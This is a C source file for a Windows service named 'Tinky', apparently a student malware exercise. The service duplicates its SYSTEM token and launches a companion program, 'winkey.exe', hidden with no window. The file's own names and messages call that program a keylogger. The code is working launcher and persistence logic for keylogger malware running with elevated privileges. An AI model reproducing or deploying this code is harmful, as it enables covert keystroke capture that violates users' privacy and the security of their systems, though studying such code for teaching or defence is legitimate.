#include "tinky.h"
#include <tchar.h>

DWORD WINAPI
ServiceWorkerThread(LPVOID lpParam)
{
    (void)lpParam;
    HANDLE hToken = NULL;
    HANDLE hSystemToken = NULL;
    HANDLE hKeyloggerProcess = NULL;
    STARTUPINFO startup_info;
    PROCESS_INFORMATION process_info;
    TCHAR keyloggerPath[MAX_PATH];

    if (!OpenProcessToken(
          GetCurrentProcess(), TOKEN_DUPLICATE | TOKEN_QUERY, &hToken)) {
        OutputDebugString("Tinky: Failed to open process token");
        return GetLastError();
    }

    if (!DuplicateTokenEx(hToken,
                          TOKEN_ALL_ACCESS,
                          NULL,
                          SecurityImpersonation,
                          TokenPrimary,
                          &hSystemToken)) {
        OutputDebugString("Tinky: Failed to duplicate token");
        CloseHandle(hToken);
        return GetLastError();
    }

    if (GetModuleFileName(NULL, keyloggerPath, MAX_PATH) == 0) {
        OutputDebugString("Tinky: Failed to get module filename");
        CloseHandle(hSystemToken);
        CloseHandle(hToken);
        return GetLastError();
    }

    TCHAR* lastBackslash = _tcsrchr(keyloggerPath, '\\');
    if (lastBackslash != NULL) {
        _tcscpy_s(lastBackslash + 1,
                  MAX_PATH - (lastBackslash - keyloggerPath + 1),
                  TEXT("winkey.exe"));
    }

    ZeroMemory(&startup_info, sizeof(startup_info));
    startup_info.cb = sizeof(startup_info);
    ZeroMemory(&process_info, sizeof(process_info));

    if (!CreateProcessAsUser(hSystemToken,
                             keyloggerPath,
                             NULL,
                             NULL,
                             NULL,
                             FALSE,
                             CREATE_NO_WINDOW,
                             NULL,
                             NULL,
                             &startup_info,
                             &process_info)) {
        OutputDebugString("Tinky: Failed to create process as user");
        CloseHandle(hSystemToken);
        CloseHandle(hToken);
        return GetLastError();
    }

    OutputDebugString("Tinky: Keylogger launched successfully");
    hKeyloggerProcess = process_info.hProcess;
    CloseHandle(process_info.hThread);
    CloseHandle(hSystemToken);
    CloseHandle(hToken);

    while (WaitForSingleObject(service_stop_event, 0) != WAIT_OBJECT_0) {
        Sleep(1000);
    }

    if (hKeyloggerProcess != NULL) {
        TerminateProcess(hKeyloggerProcess, 0);
        CloseHandle(hKeyloggerProcess);
    }

    return ERROR_SUCCESS;
}

VOID WINAPI
ServiceMain(DWORD argc, LPTSTR* argv)
{
    (void)argc;
    (void)argv;

    service_status_handle =
      RegisterServiceCtrlHandler(SERVICE_NAME, ServiceCtrlHandler);
    if (service_status_handle == NULL) {
        goto EXIT;
    }

    ZeroMemory(&service_status, sizeof(service_status));
    service_status.dwServiceType = SERVICE_WIN32_OWN_PROCESS;
    service_status.dwControlsAccepted = 0;
    service_status.dwCurrentState = SERVICE_START_PENDING;
    service_status.dwWin32ExitCode = 0;
    service_status.dwServiceSpecificExitCode = 0;
    service_status.dwCheckPoint = 0;

    if (SetServiceStatus(service_status_handle, &service_status) == FALSE) {
        OutputDebugString(
          "Tinky: ServiceMain: SetServiceStatus returned error");
    }

    service_stop_event = CreateEvent(NULL, TRUE, FALSE, NULL);
    if (service_stop_event == NULL) {
        service_status.dwControlsAccepted = 0;
        service_status.dwCurrentState = SERVICE_STOPPED;
        service_status.dwWin32ExitCode = GetLastError();
        service_status.dwCheckPoint = 1;

        if (SetServiceStatus(service_status_handle, &service_status) == FALSE) {
            OutputDebugString(
              "Tinky: ServiceMain: SetServiceStatus returned error");
        }
        goto EXIT;
    }

    service_status.dwControlsAccepted = SERVICE_ACCEPT_STOP;
    service_status.dwCurrentState = SERVICE_RUNNING;
    service_status.dwWin32ExitCode = 0;
    service_status.dwCheckPoint = 0;

    if (SetServiceStatus(service_status_handle, &service_status) == FALSE) {
        OutputDebugString(
          "Tinky: ServiceMain: SetServiceStatus returned error");
    }

    HANDLE hThread = CreateThread(NULL, 0, ServiceWorkerThread, NULL, 0, NULL);

    WaitForSingleObject(hThread, INFINITE);

    CloseHandle(service_stop_event);
    service_status.dwControlsAccepted = 0;
    service_status.dwCurrentState = SERVICE_STOPPED;
    service_status.dwWin32ExitCode = 0;
    service_status.dwCheckPoint = 3;

    if (SetServiceStatus(service_status_handle, &service_status) == FALSE) {
        OutputDebugString(
          "Tinky: ServiceMain: SetServiceStatus returned error");
    }

EXIT:
    return;
}
